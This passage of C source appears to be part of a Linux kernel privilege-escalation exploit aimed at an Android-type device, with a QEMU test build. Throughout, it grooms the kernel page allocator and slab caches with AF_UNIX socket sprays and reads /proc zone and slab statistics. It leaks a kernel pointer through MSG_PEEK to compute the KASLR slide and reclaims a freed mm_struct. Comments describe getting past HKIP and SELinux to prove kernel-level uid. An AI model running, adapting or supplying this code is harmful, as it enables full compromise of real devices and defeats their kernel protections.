			if (sscanf(ln + 4, "%d", &cpu) == 1 &&
			    cpu >= 0 && cpu < 64)
				cur_cpu = cpu;
		} else if (!strncmp(ln, "count:", 6)) {
			long v;
			if (cur_cpu >= 0 &&
			    sscanf(ln + 6, "%ld", &v) == 1) {
				cur.pcp_count[cur_cpu] = v;
				cur.seen_count |= 1ull << cur_cpu;
			}
		} else if (!strncmp(ln, "high:", 5)) {
			long v;
			if (cur_cpu >= 0 &&
			    sscanf(ln + 5, "%ld", &v) == 1) {
				cur.pcp_high[cur_cpu] = v;
				cur.seen_high |= 1ull << cur_cpu;
			}
		} else if (!strncmp(ln, "batch:", 6)) {
			long v;
			if (cur_cpu >= 0 &&
			    sscanf(ln + 6, "%ld", &v) == 1) {
				cur.pcp_batch[cur_cpu] = v;
				cur.seen_batch |= 1ull << cur_cpu;
			}
		} else if (!strncmp(ln, "vm stats threshold:", 19)) {
			long v;
			if (cur_cpu >= 0 &&
			    sscanf(ln + 19, "%ld", &v) == 1) {
				cur.pcp_thresh[cur_cpu] = v;
				cur.seen_thresh |= 1ull << cur_cpu;
			}
		}
	}
	if (in_zone && cur.managed > 0) {
		populated++;
		if (strcmp(cur.name, "DMA") != 0)
			bad_zone = 1;
		*out = cur;
	}
	if (populated != 1 || bad_zone)
		return -1;
	unsigned long long bit = 1ull << GL_GROOM_CPU;
	if (!out->have_free || !out->have_min || !out->have_low ||
	    !out->have_high || !out->have_managed || !out->have_hh ||
	    !out->have_cma || !out->have_prot)
		return -1;
	if (!(out->seen_count & bit) || !(out->seen_high & bit) ||
	    !(out->seen_batch & bit))
		return -1;
	out->ok = 1;
	return 0;
}

static long r6_zone_A(const struct r6_zone_snap *z)
{
	return z->free_p - z->cma - z->hh;
}

static long r6_zone_a_floor(const struct r6_zone_snap *z)
{
	long a = z->low + z->reserve + 1024;
	long b = z->high + z->reserve + 8;
	return (a > b ? a : b) + 2048;
}

static long r6_zone_max_hh_eff(const struct r6_zone_snap *z)
{
	long m = z->managed / 100 + 1024;
	return ((m + 1023) / 1024) * 1024;
}

static int r6_monitor_check(const char *where)
{
	struct r6_zone_snap z;
	if (r6_zone_read(&z) != 0) {
		printf("[reclaim] ABORT-CAPTURE-PREP: monitor(%s) zoneinfo "
		       "unreadable\n", where);
		fflush(stdout);
		return -1;
	}
	long A = r6_zone_A(&z), fl = r6_zone_a_floor(&z);
	if (z.hh != g_r6_hh0 || A < fl) {
		printf("[reclaim] ABORT-CAPTURE-PREP: monitor(%s) hh=%ld "
		       "want=%ld A=%ld floor=%ld\n", where, z.hh, g_r6_hh0,
		       A, fl);
		fflush(stdout);
		return -1;
	}
	return 0;
}

static void r6_early_init(void)
{
	if (sysconf(_SC_PAGESIZE) != PAGE_SIZE_BYTES)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "page size %ld != 4096", sysconf(_SC_PAGESIZE));
	/* Prefault/initialise static buffers before the target slab exists. */
	memset(r6_drain_payload, 0x5a, sizeof(r6_drain_payload));
	memset(r6_peek_buf, 0, sizeof(r6_peek_buf));
	memset(r6_warm_payload, 0x33, sizeof(r6_warm_payload));
	memset(r6_recv128, 0, sizeof(r6_recv128));
	memset(r6_warm_buf, 0, sizeof(r6_warm_buf));
	memset(r6_seed_rx, 0, sizeof(r6_seed_rx));
#ifndef GL_DEVICE_BUILD
	memset(r6_test_48k, 0, sizeof(r6_test_48k));
#endif

	struct r6_slab_snap ss;
	if (r6_slab_read(&ss) != 0 || !ss.mm.ok || !ss.skbuff.ok ||
	    !ss.dma4k.ok)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "early slabinfo parse failed mm=%d skbuff=%d dma4k=%d",
			  ss.mm.ok, ss.skbuff.ok, ss.dma4k.ok);
	struct mm_slabinfo mi;
	if (mm_slabinfo_read(&mi) != 0)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "early cached /proc/slabinfo read failed");
	struct r6_zone_snap z;
	if (r6_zone_read(&z) != 0)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "early zoneinfo parse failed");
	if (z.pcp_batch[GL_GROOM_CPU] <= 8 ||
	    z.pcp_high[GL_GROOM_CPU] <= 0)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "CPU%d pageset batch=%ld high=%ld invalid",
			  GL_GROOM_CPU, z.pcp_batch[GL_GROOM_CPU],
			  z.pcp_high[GL_GROOM_CPU]);
	g_r6_hh0 = z.hh;
#ifdef GL_R7_TPL_CAPTURE
	if (g_r6_hh0 != 0)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "R7 early hh0=%ld != 0", g_r6_hh0);
#endif
	long A = r6_zone_A(&z), fl = r6_zone_a_floor(&z);
	if (A < fl)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "early A=%ld < A_FLOOR=%ld", A, fl);
	printf("[reclaim] r6-early: hh0=%ld free=%ld cma=%ld A=%ld "
	       "floor=%ld batch=%ld high=%ld managed=%ld\n",
	       g_r6_hh0, z.free_p, z.cma, A, fl,
	       z.pcp_batch[GL_GROOM_CPU], z.pcp_high[GL_GROOM_CPU],
	       z.managed);
	fflush(stdout);
}

#ifndef GL_DEVICE_BUILD
static int r6_test_mode_is(const char *mode)
{
	const char *e = getenv("GL_R6_TEST");
	return e && !strcmp(e, mode);
}

static void r6_test_pause(const char *point, uint64_t S)
{
	const char *e = getenv("GL_R6_TEST");
	if (!e || !*e)
		return;
	printf("[r6-test] point=%s mode=%s S=%#llx\n", point, e,
	       (unsigned long long)S);
	fflush(stdout);
	sleep(20);
}
#endif

static int r6_pair_create(int p[2], int type)
{
	int bufsz = 8 << 20;
	if (socketpair(AF_UNIX, type, 0, p) < 0)
		return -1;
	int ok = 0;
	if (setsockopt(p[0], SOL_SOCKET, SO_SNDBUF, &bufsz,
		       sizeof(bufsz)) < 0 ||
	    setsockopt(p[0], SOL_SOCKET, SO_RCVBUF, &bufsz,
		       sizeof(bufsz)) < 0 ||
	    setsockopt(p[1], SOL_SOCKET, SO_SNDBUF, &bufsz,
		       sizeof(bufsz)) < 0 ||
	    setsockopt(p[1], SOL_SOCKET, SO_RCVBUF, &bufsz,
		       sizeof(bufsz)) < 0)
		ok = -1;
	int snd = 0;
	socklen_t sl = sizeof(snd);
	if (getsockopt(p[0], SOL_SOCKET, SO_SNDBUF, &snd, &sl) < 0)
		ok = -1;
	if (snd < 16 * 1024 * 1024)
		ok = -1;
	if (snd > 0)
		g_r6_sndbuf = snd;
	return ok;
}

static int r6_setup_sockets(void)
{
	for (unsigned i = 0; i < GL_R6_WARM_PAIRS; i++)
		if (r6_pair_create(r6_warm[i], SOCK_DGRAM) != 0)
			return -1;
	if (r6_pair_create(r6_seed, SOCK_DGRAM) != 0)
		return -1;
	if (r6_pair_create(r6_seeddummy, SOCK_DGRAM) != 0)
		return -1;
#ifdef GL_R7_TPL_CAPTURE
	if (r6_pair_create(r6_cap, SOCK_DGRAM) != 0)
		return -1;
#else
	if (r6_pair_create(r6_cap, SOCK_STREAM) != 0)
		return -1;
#endif
	return 0;
}

static void r6_send_drain_payload(int fd, const char *what)
{
	errno = 0;
	ssize_t r = send(fd, r6_drain_payload, GL_R6_DRAIN_LEN, MSG_DONTWAIT);
	if (r != GL_R6_DRAIN_LEN) {
		int e = errno;
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "%s send rc=%zd errno=%d (%s)", what, r, e,
			  strerror(e));
	}
}

static void r6_send_warm128(int fd)
{
	errno = 0;
	ssize_t r = send(fd, r6_warm_payload, 128, MSG_DONTWAIT);
	if (r != 128) {
		int e = errno;
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "prewarm send rc=%zd errno=%d (%s)", r, e,
			  strerror(e));
	}
}

static void r6_drain_send_one(void)
{
	if (r6_drain_n <= 0)
		r6_abortf(5, "ABORT-DRAIN", "no drain sockets");
	int s = (int)(r6_drain_next % r6_drain_n);
	if (r6_drain_sock_sent[s] >= r6_drain_per_sock_cap)
		r6_abortf(5, "ABORT-DRAIN",
			  "drain socket %d quota exhausted (%ld/%ld)", s,
			  r6_drain_sock_sent[s], r6_drain_per_sock_cap);
	errno = 0;
	ssize_t r = send(r6_drain[s][0], r6_drain_payload, GL_R6_DRAIN_LEN,
			 MSG_DONTWAIT);
	if (r != GL_R6_DRAIN_LEN) {
		int e = errno;
		r6_abortf(5, "ABORT-DRAIN",
			  "send rc=%zd errno=%d (%s) socket=%d", r, e,
			  strerror(e), s);
	}
	r6_drain_sock_sent[s]++;
	r6_drain_next = (r6_drain_next + 1) % r6_drain_n;
	r6_drain_msgs++;
}

static int open_mem_path(pid_t pid)
{
	char path[64];
	snprintf(path, sizeof(path), "/proc/%d/mem", pid);
	return open(path, O_PATH | O_CLOEXEC);
}

static void r6_check_same_inode(int mem_fd, int path_fd, pid_t pid)
{
	struct stat a, b;
	if (fstat(mem_fd, &a) != 0 || fstat(path_fd, &b) != 0 ||
	    a.st_dev != b.st_dev || a.st_ino != b.st_ino)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "O_PATH/memfd fstat mismatch pid=%d", (int)pid);
}

static void r6_open_guards(pid_t pid, int *mem_fd, int *path_fd)
{
	int mf = open_mem(pid);
	if (mf < 0) {
		char path[64];
		snprintf(path, sizeof(path), "/proc/%d/mem", pid);
		printf("[reclaim] FATAL: open %s failed: %s; fail-closed "
		       "pause\n", path, strerror(errno));
		fflush(stdout);
		for (;;)
			pause();
	}
	int pf = open_mem_path(pid);
	if (pf < 0) {
		char path[64];
		snprintf(path, sizeof(path), "/proc/%d/mem", pid);
		printf("[reclaim] FATAL: open(O_PATH) %s failed: %s; "
		       "fail-closed pause\n", path, strerror(errno));
		fflush(stdout);
		for (;;)
			pause();
	}
	r6_check_same_inode(mf, pf, pid);
	*mem_fd = mf;
	*path_fd = pf;
}

static long r6_read_long_file(const char *path)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	char buf[128];
	ssize_t n = read(fd, buf, sizeof(buf) - 1);
	int e = errno;
	close(fd);
	if (n <= 0) {
		errno = e;
		return -1;
	}
	buf[n] = '\0';
	char *end = NULL;
	long v = strtol(buf, &end, 10);
	if (end == buf) {
		errno = EINVAL;
		return -1;
	}
	return v;
}

static long r6_vmlck_kb(void)
{
	int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	char buf[4096];
	ssize_t n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	char *p = strstr(buf, "VmLck:");
	if (!p)
		return -1;
	long kb = -1;
	if (sscanf(p + 6, "%ld", &kb) != 1)
		return -1;
	return kb;
}

static int r6_memcg_root(void)
{
	int fd = open("/proc/self/cgroup", O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	char buf[2048];
	ssize_t n = read(fd, buf, sizeof(buf) - 1);
	int e = errno;
	close(fd);
	if (n < 0) {
		errno = e;
		return -1;
	}
	if (n == 0)
		return 1;	/* QEMU/no cgroup mount: no memory line */
	buf[n] = '\0';
	char *save = NULL;
	for (char *line = strtok_r(buf, "\n", &save); line;
	     line = strtok_r(NULL, "\n", &save)) {
		char *p = strstr(line, "memory:");
		if (!p)
			continue;
		p += 7;
		while (*p == ' ' || *p == '\t')
			p++;
		char *e = p;
		while (*e && *e != ' ' && *e != '\t')
			e++;
		if (!(p[0] == '/' && (p + 1 == e || (p[1] == '/' && p + 2 == e))))
			return 0;
	}
	return 1;
}

struct r6_confirm_res {
	int confirmed;
	long conf_pages;
	long A_conf0;
	long A_min;
	long iters;
	long pcp_conf0;
	long pcp_end;
	struct r6_slab_snap slab_end;
	struct r6_zone_snap zone_end;
};

static void r6_confirm_empty(struct r6_confirm_res *res)
{
	memset(res, 0, sizeof(*res));
	long conf_pages = 0;
	long A_conf0 = 0;
	long A_min = -1;
	int done = 0;
	struct r6_slab_snap pre_s, post_s;
	struct r6_zone_snap pre_z, post_z;
#ifndef GL_DEVICE_BUILD
	int test_ambig = r6_test_mode_is("AMBIG");
	int test_pair[2] = {-1, -1};
	if (test_ambig) {
		if (r6_pair_create(test_pair, SOCK_DGRAM) != 0)
			r6_abortf(5, "ABORT-DRAIN",
				  "test pair create failed errno=%d", errno);
	}
	if (r6_test_mode_is("ORDER3")) {
		int k = r6_test_o3_idx++;
		if (k < 2 && r6_test_o3_pair[k][1] >= 0) {
			errno = 0;
			ssize_t tr = recv(r6_test_o3_pair[k][1], r6_test_48k,
					  48832, MSG_DONTWAIT);
			if (tr != 48832)
				r6_abortf(5, "ABORT-DRAIN",
					  "ORDER3 inject recv=%zd errno=%d",
					  tr, errno);
			close(r6_test_o3_pair[k][0]);
			close(r6_test_o3_pair[k][1]);
			r6_test_o3_pair[k][0] = -1;
			r6_test_o3_pair[k][1] = -1;
		}
	}
#endif
	for (int iter = 0; iter < 4096; iter++) {
		res->iters = iter + 1;
		if (r6_slab_read(&pre_s) != 0 || !pre_s.dma4k.ok ||
		    !pre_s.skbuff.ok)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm slabinfo unreadable iter=%d", iter);
		if (r6_zone_read(&pre_z) != 0)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm zoneinfo unreadable iter=%d", iter);
		if (pre_z.hh != g_r6_hh0)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm hh=%ld want=%ld iter=%d",
				  pre_z.hh, g_r6_hh0, iter);
		if (pre_z.pcp_batch[GL_GROOM_CPU] <= 8)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm CPU%d batch=%ld <=8 iter=%d",
				  GL_GROOM_CPU,
				  pre_z.pcp_batch[GL_GROOM_CPU], iter);
		long A_cur = r6_zone_A(&pre_z);
		long fl = r6_zone_a_floor(&pre_z);
		if (A_cur < fl + 256)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm A=%ld < floor+256=%ld iter=%d",
				  A_cur, fl + 256, iter);
		if (iter == 0) {
			A_conf0 = A_cur;
			res->pcp_conf0 = pre_z.pcp_count[GL_GROOM_CPU];
		}
		if (A_conf0 - conf_pages - 256 < fl + 256)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm A accounting: A_conf0=%ld "
				  "conf_pages=%ld floor=%ld iter=%d",
				  A_conf0, conf_pages, fl, iter);
		r6_drain_send_one();
#ifndef GL_DEVICE_BUILD
		if (test_ambig && iter == 0) {
			for (int j = 0; j < 9; j++) {
				errno = 0;
				ssize_t ar = send(test_pair[0], r6_drain_payload,
						  GL_R6_DRAIN_LEN, MSG_DONTWAIT);
				if (ar != GL_R6_DRAIN_LEN)
					r6_abortf(5, "ABORT-DRAIN",
						  "AMBIG inject send=%zd errno=%d",
						  ar, errno);
			}
		}
#endif
		if (r6_slab_read(&post_s) != 0 || !post_s.dma4k.ok ||
		    !post_s.skbuff.ok)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm post-slab unreadable iter=%d", iter);
		if (r6_zone_read(&post_z) != 0)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm post-zone unreadable iter=%d", iter);
		long A_after = r6_zone_A(&post_z);
		long fl2 = r6_zone_a_floor(&post_z);
		if (post_z.hh != g_r6_hh0 || A_after < fl2 + 256)
			r6_abortf(5, "ABORT-DRAIN",
				  "confirm post A=%ld hh=%ld iter=%d",
				  A_after, post_z.hh, iter);
		if (A_min < 0 || A_after < A_min)
			A_min = A_after;
		if (pre_s.skbuff.num_slabs != post_s.skbuff.num_slabs ||
		    pre_s.skbuff.num_objs != post_s.skbuff.num_objs)
			r6_abortf(5, "ABORT-DRAIN-AMBIG",
				  "confirm skbuff changed iter=%d "
				  "(%ld/%ld -> %ld/%ld)", iter,
				  pre_s.skbuff.num_slabs,
				  pre_s.skbuff.num_objs,
				  post_s.skbuff.num_slabs,
				  post_s.skbuff.num_objs);
		long ds = post_s.dma4k.num_slabs - pre_s.dma4k.num_slabs;
		long dn = post_s.dma4k.num_objs - pre_s.dma4k.num_objs;
		if (ds == 0 && dn == 0) {
			if (A_conf0 - conf_pages - 256 < fl2 + 256)
				r6_abortf(5, "ABORT-DRAIN",
					  "confirm A acct2 iter=%d", iter);
			continue;
		} else if (ds == 1 && dn == 8) {
			conf_pages += 8;
			if (A_conf0 - conf_pages - 256 < fl2 + 256)
				r6_abortf(5, "ABORT-DRAIN",
					  "confirm A acct3 iter=%d", iter);
			continue;
		} else if (ds == 1 && dn == 1) {
			conf_pages += 1;
			if (A_conf0 - conf_pages - 256 < fl2 + 256)
				r6_abortf(5, "ABORT-DRAIN",
					  "confirm A acct4 iter=%d", iter);
			done = 1;
			res->slab_end = post_s;
			res->zone_end = post_z;
			res->pcp_end = post_z.pcp_count[GL_GROOM_CPU];
			break;
		} else {
			r6_abortf(5, "ABORT-DRAIN-AMBIG",
				  "confirm delta=(%ld,%ld) iter=%d",
				  ds, dn, iter);
		}
	}
	if (!done)
		r6_abortf(5, "ABORT-DRAIN",
			  "confirm did not reach fallback slab in 4096 rounds");
	res->confirmed = 1;
	res->conf_pages = conf_pages;
	res->A_conf0 = A_conf0;
	res->A_min = A_min;
}

static void capture_r6_stream_peek(int cap_fd, const unsigned char *sent,
				   unsigned char *peek_buf, size_t len)
{
	g_cap_slide = 0;
	if (cap_fd < 0 || !sent || !peek_buf || len != GL_R6_CAP_LEN) {
		printf("[capture] r6 stream: invalid args cap_fd=%d len=%zu\n",
		       cap_fd, len);
		fflush(stdout);
		return;
	}
	int zero = 0;
	if (setsockopt(cap_fd, SOL_SOCKET, SO_PEEK_OFF, &zero,
		       sizeof(zero)) < 0) {
		printf("[capture] r6 stream: SO_PEEK_OFF reset failed errno=%d\n",
		       errno);
		fflush(stdout);
		return;
	}
	errno = 0;
	ssize_t n = recv(cap_fd, peek_buf, GL_R6_CAP_LEN,
			 MSG_PEEK | MSG_DONTWAIT);
	if (n != (ssize_t)GL_R6_CAP_LEN) {
		printf("[capture] r6 stream: len=%zu peek=%zd errno=%d "
		       "valid=0 slide=0 2MB_aligned=0\n",
		       len, n, errno);
		fflush(stdout);
		return;
	}
	size_t off = GL_R6_CAP_FRAG_OFF + 0x150;
	uint64_t v = 0, s = 0;
	memcpy(&v, peek_buf + off, 8);
	memcpy(&s, sent + off, 8);
	uint64_t sl = v - GL_LINK_RT_SCHED_CLASS;
	int valid = (v >= 0xffff000000000000ull && v != s &&
		     (sl & 0x1fffffull) == 0);
	if (valid)
		g_cap_slide = sl;
	else
		g_cap_slide = 0;
	for (size_t k = 0; k + 7 < len; k += 8) {
		uint64_t a, b;
		if (!memcmp(peek_buf + k, sent + k, 8))
			continue;
		memcpy(&a, sent + k, 8);
		memcpy(&b, peek_buf + k, 8);
		size_t koff = (k >= GL_R6_CAP_FRAG_OFF) ? k - GL_R6_CAP_FRAG_OFF : k;
		printf("[capture]   +%#04zx (kernel %#zx): %#llx -> %#llx\n",
		       k, koff, (unsigned long long)a, (unsigned long long)b);
	}
	printf("[capture] r6 stream: len=%zu peek=%zd valid=%d slide=%#llx "
	       "2MB_aligned=%d\n",
	       len, n, valid, (unsigned long long)g_cap_slide,
	       (g_cap_slide & 0x1fffffull) == 0);
	fflush(stdout);
}


#ifdef GL_R7_TPL_CAPTURE
static void r7_tpl_send_one(void)
{
	errno = 0;
	ssize_t r = send(r6_cap[0], r6_cap_payload, GL_R6_DRAIN_LEN,
			 MSG_DONTWAIT);
	if (r != GL_R6_DRAIN_LEN) {
		int e = errno;
		r6_abortf(6, "ABORT-CAPTURE-SEND",
			  "R7 tpl send rc=%zd errno=%d (%s) want=%d",
			  r, e, strerror(e), GL_R6_DRAIN_LEN);
	}
}

static void r7_tpl_check_zone(long msgs, long groups)
{
	struct r6_zone_snap z;
	if (r6_zone_read(&z) != 0)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "R7 tpl zoneinfo unreadable msgs=%ld groups=%ld",
			  msgs, groups);
	long fl = r6_zone_a_floor(&z);
	long A = r6_zone_A(&z);
	if (z.hh != g_r6_hh0 || A < fl + 256 ||
	    sched_getcpu() != GL_GROOM_CPU)
		r6_abortf(5, "ABORT-CAPTURE-PREP",
			  "R7 tpl zone/hh/cpu fail msgs=%ld groups=%ld "
			  "A=%ld floor=%ld hh=%ld hh0=%ld cpu=%d want=%d",
			  msgs, groups, A, fl, z.hh, g_r6_hh0,
			  sched_getcpu(), GL_GROOM_CPU);
}

static void r7_tpl_capture_loop(const struct r6_slab_snap *pre,
				long pre_f4k, long *out_f4k_delta)
{
	struct r6_slab_snap cur = *pre;
	long cur_f4k = pre_f4k;
	long groups = 0;
	long msgs = 0;

	for (;;) {
		if (msgs >= GL_R7_TPL_MSGS_MAX)
			r6_abortf(5, "ABORT-CAPTURE-PREP",
				  "R7 tpl max msgs=%ld groups=%ld at cap %d",
				  msgs, groups, GL_R7_TPL_MSGS_MAX);
		r7_tpl_send_one();
		msgs++;
		struct r6_slab_snap s1;
		if (r6_slab_read(&s1) != 0 || !s1.mm.ok ||
		    !s1.skbuff.ok || !s1.dma4k.ok)
			r6_abortf(5, "ABORT-CAPTURE-PREP",
				  "R7 tpl slabinfo unreadable msgs=%ld",
				  msgs);
		if (s1.skbuff.num_slabs != pre->skbuff.num_slabs ||
		    s1.skbuff.num_objs != pre->skbuff.num_objs)
			r6_abortf(6, "ABORT-CAPTURE-VERIFY",
				  "R7 tpl skbuff slab changed msgs=%ld "
				  "skbuff=(%ld/%ld->%ld/%ld)", msgs,
				  pre->skbuff.num_slabs,
				  pre->skbuff.num_objs,
				  s1.skbuff.num_slabs,
				  s1.skbuff.num_objs);
		long f1 = 0;
		if (r6_f4k_calc(&s1.dma4k, &f1) != 0)
			r6_abortf(5, "ABORT-CAPTURE-PREP",
				  "R7 tpl F4k invalid msgs=%ld", msgs);
		long ds = s1.dma4k.num_slabs - cur.dma4k.num_slabs;
		long dn = s1.dma4k.num_objs - cur.dma4k.num_objs;
		long df = f1 - cur_f4k;
		if (ds == 1 && dn == 8 && df == 0) {
			/* New order-3 dma4k slab: first object seen; send 7 more
			 * template messages to fill all 8 objects of this slab. */
			if (msgs + 7 > GL_R7_TPL_MSGS_MAX)
				r6_abortf(5, "ABORT-CAPTURE-PREP",
					  "R7 tpl max during fill msgs=%ld",
					  msgs);
			for (int k = 0; k < 7; k++) {
				r7_tpl_send_one();
				msgs++;
			}
			struct r6_slab_snap s2;
			if (r6_slab_read(&s2) != 0 || !s2.mm.ok ||
			    !s2.skbuff.ok || !s2.dma4k.ok)
				r6_abortf(5, "ABORT-CAPTURE-PREP",
					  "R7 tpl fill slabinfo unreadable "
					  "msgs=%ld", msgs);
			if (s2.skbuff.num_slabs != pre->skbuff.num_slabs ||
			    s2.skbuff.num_objs != pre->skbuff.num_objs)
				r6_abortf(6, "ABORT-CAPTURE-VERIFY",
					  "R7 tpl skbuff slab changed during fill "
					  "msgs=%ld", msgs);
			long f2 = 0;
			if (r6_f4k_calc(&s2.dma4k, &f2) != 0 ||
			    s2.dma4k.num_slabs != s1.dma4k.num_slabs ||
			    s2.dma4k.num_objs != s1.dma4k.num_objs ||
			    f2 != f1)
				r6_abortf(6, "ABORT-CAPTURE-VERIFY",
					  "R7 tpl fill slab delta unexpected "
					  "msgs=%ld ds=%ld dn=%ld df=%ld",
					  msgs,
					  s2.dma4k.num_slabs - s1.dma4k.num_slabs,
					  s2.dma4k.num_objs - s1.dma4k.num_objs,
					  f2 - f1);
			groups++;
			cur = s2;
			cur_f4k = f1;
			r7_tpl_check_zone(msgs, groups);
		} else if (ds == 1 && dn == 1 && df == 1) {
			/* order-0 fallback slab: no UNMOVABLE order>=3 block
			 * was available for this send. */
			if (groups == 0)
				r6_abortf(5, "ABORT-CAPTURE-PREP",
					  "R7 tpl no order3 slab captured "
					  "(groups=0 msgs=%ld)", msgs);
			cur = s1;
			cur_f4k = f1;
			break;
		} else {
			r6_abortf(6, "ABORT-CAPTURE-VERIFY",
				  "R7 tpl unexpected slab delta msgs=%ld "
				  "groups=%ld ds=%ld dn=%ld df=%ld",
				  msgs, groups, ds, dn, df);
		}
	}
	r7_tpl_check_zone(msgs, groups);
	g_r7_tpl_msgs = msgs;
	g_r7_tpl_groups = groups;
	g_r7_tpl_f4k_delta = cur_f4k - pre_f4k;
	*out_f4k_delta = g_r7_tpl_f4k_delta;
}

static void capture_r6_dgram_peek(int cap_fd, const unsigned char *sent,
				  unsigned char *peek_buf, size_t len,
				  long nmsgs)
{
	g_cap_slide = 0;
	if (cap_fd < 0 || !sent || !peek_buf || len != GL_R6_DRAIN_LEN ||
	    nmsgs <= 0) {
		printf("[capture] r6 stream: mode=dgram_tpl msgs=%ld "
		       "scan_idx=-1 len=%zu peek=0 valid=0 slide=0 "
		       "2MB_aligned=0 invalid_args\n", nmsgs, len);
		fflush(stdout);
		return;
	}
	const size_t off = 0x150;
	uint64_t s = 0;
	memcpy(&s, sent + off, 8);
	for (long k = 0; k < nmsgs; k++) {
		int poff = (int)(k * (long)len);
		if (setsockopt(cap_fd, SOL_SOCKET, SO_PEEK_OFF, &poff,
			       sizeof(poff)) < 0) {
			printf("[capture] r6 stream: mode=dgram_tpl msgs=%ld "
			       "scan_idx=%ld len=%zu peek=0 valid=0 slide=0 "
			       "2MB_aligned=0 so_peek_off_errno=%d\n",
			       nmsgs, k, len, errno);
			fflush(stdout);
			return;
		}
		errno = 0;
		ssize_t n = recv(cap_fd, peek_buf, len,
				 MSG_PEEK | MSG_DONTWAIT);
		if (n != (ssize_t)len) {
			printf("[capture] r6 stream: mode=dgram_tpl msgs=%ld "
			       "scan_idx=%ld len=%zu peek=%zd valid=0 slide=0 "
			       "2MB_aligned=0 recv_errno=%d\n",
			       nmsgs, k, len, n, errno);
			fflush(stdout);
			return;
		}
		uint64_t v = 0;
		memcpy(&v, peek_buf + off, 8);
		uint64_t sl = v - GL_LINK_RT_SCHED_CLASS;
		if (v >= 0xffff000000000000ull && v != s &&
		    (sl & 0x1fffffull) == 0) {
			g_cap_slide = sl;
			printf("[capture] r6 stream: mode=dgram_tpl msgs=%ld "
			       "scan_idx=%ld len=%zu peek=%zd valid=1 "
			       "slide=%#llx 2MB_aligned=%d\n",
			       nmsgs, k, len, n,
			       (unsigned long long)g_cap_slide,
			       (g_cap_slide & 0x1fffffull) == 0);
			fflush(stdout);
			return;
		}
	}
	printf("[capture] r6 stream: mode=dgram_tpl msgs=%ld scan_idx=-1 "
	       "len=%zu peek=%zu valid=0 slide=0 2MB_aligned=0\n",
	       nmsgs, len, len);
	fflush(stdout);
}
#endif /* GL_R7_TPL_CAPTURE */
#endif /* GL_R6_CAPTURE_PREP */

#define KPF_SLAB_BIT 7

/* Sanity-check that an address really looks like a live mm_struct.
 *
 * kpageflags cannot answer this on this kernel: a full scan of the 2 GiB PFN
 * space reported zero pages with KPF_SLAB
 * (work/logs/ps-test.log: "total slab pages in RAM: 0"), so the PG_slab bit is
 * unusable here and every earlier "slab=no" reading was meaningless.
 *
 * Content is a better witness.  On this kernel struct mm_struct starts with
 * `struct vm_area_struct *mmap`, followed by mmap_cache/mmap_base/task_size and
 * then the pgd.  A live mm must have:
 *   - mmap either NULL (no vmas) or a kernel pointer
 *   - task_size == TASK_SIZE (a specific constant for 39-bit VA)
 *   - pgd pointing into a kernel address
 * A freed page instead contains buddy allocator list pointers and poison, so
 * these fields stop looking like a coherent mm.
 */
static void describe_mm(uint64_t mm)
{
    if (!mm) return;
    volatile uint64_t *p = (volatile uint64_t *)mm;
    printf("[reclaim] mm contents: mmap=%#llx mmap_cache=%#llx base=%#llx task_size=%#llx pgd=%#llx\n",
           (unsigned long long)p[0], (unsigned long long)p[1],
           (unsigned long long)p[2], (unsigned long long)p[3],
           (unsigned long long)p[4]);
    fflush(stdout);
}

volatile uint64_t g_reclaim_mm;
volatile uint64_t g_reclaim_page_va;
/* Left 0: the GDB script derives struct page * from page_va using the
 * kernel's own vmemmap relation, which is more trustworthy than anything the
 * probe could compute without kernel headers. */
volatile uint64_t g_reclaim_page_struct;
volatile uint64_t g_reclaim_marker;
volatile int      g_reclaim_hold;

/* The device build uses a 32 KiB datagram so the skb data allocation is
 * order-3 instead of order-0; the assert only holds for the QEMU sizing. */
#ifndef GL_R6_CAPTURE_PREP
#ifndef GL_SPRAY_ORDER3
_Static_assert(SPRAY_BYTES + SKB_SHARED_BYTES == 4096,
               "AF_UNIX datagram must fill one dma-kmalloc-4k object");
#else
/* Device build: 32448 + 320 = 32768, i.e. one order-3 block, so the datagram's
 * skb data allocation competes for the discarded mm_struct slab. */
_Static_assert(SPRAY_BYTES + SKB_SHARED_BYTES == 32768,
               "order-3 datagram must fill one 32 KiB block");
#endif
#endif

struct cache_info {
    long active;
    long total;
    long object_size;
    long objects_per_slab;
    long pages_per_slab;
    long slabs;
};

struct proc_ref {
    pid_t pid;
    int mem_fd;
};

struct shared_result {
    volatile int go;
    volatile int state;
    volatile uint64_t mm;
    /* Live-child hardening handshake (the target leaker A never uses these):
     * the parent requests hardening right before the first chain write (so B
     * still has PDEATHSIG if the parent dies earlier), and polls
     * harden_status: 0 = pending, 1 = prctl+setsid+sigmask all succeeded,
     * -1 = failed (the parent parks instead of writing). */
    volatile int harden_req;
    volatile int harden_status;
    /* SELinux-independent B proof channel: after the HKIP gate open returns
     * (even with EACCES), B publishes its real uid/euid and gate result here,
     * then RELEASE-stores stage=1.  If HKIP kills B in the gate, stage stays
     * 0.  The parent (still shell SID) polls ACQUIRE and prints the marker on
     * its own stdout, so a kernel-SID B cannot hide its result behind SELinux
     * pipe/file restrictions. */
    volatile int kernel_proof_stage;
    volatile int kernel_proof_uid;
    volatile int kernel_proof_euid;
    volatile int kernel_proof_gate_fd;
    volatile int kernel_proof_gate_errno;
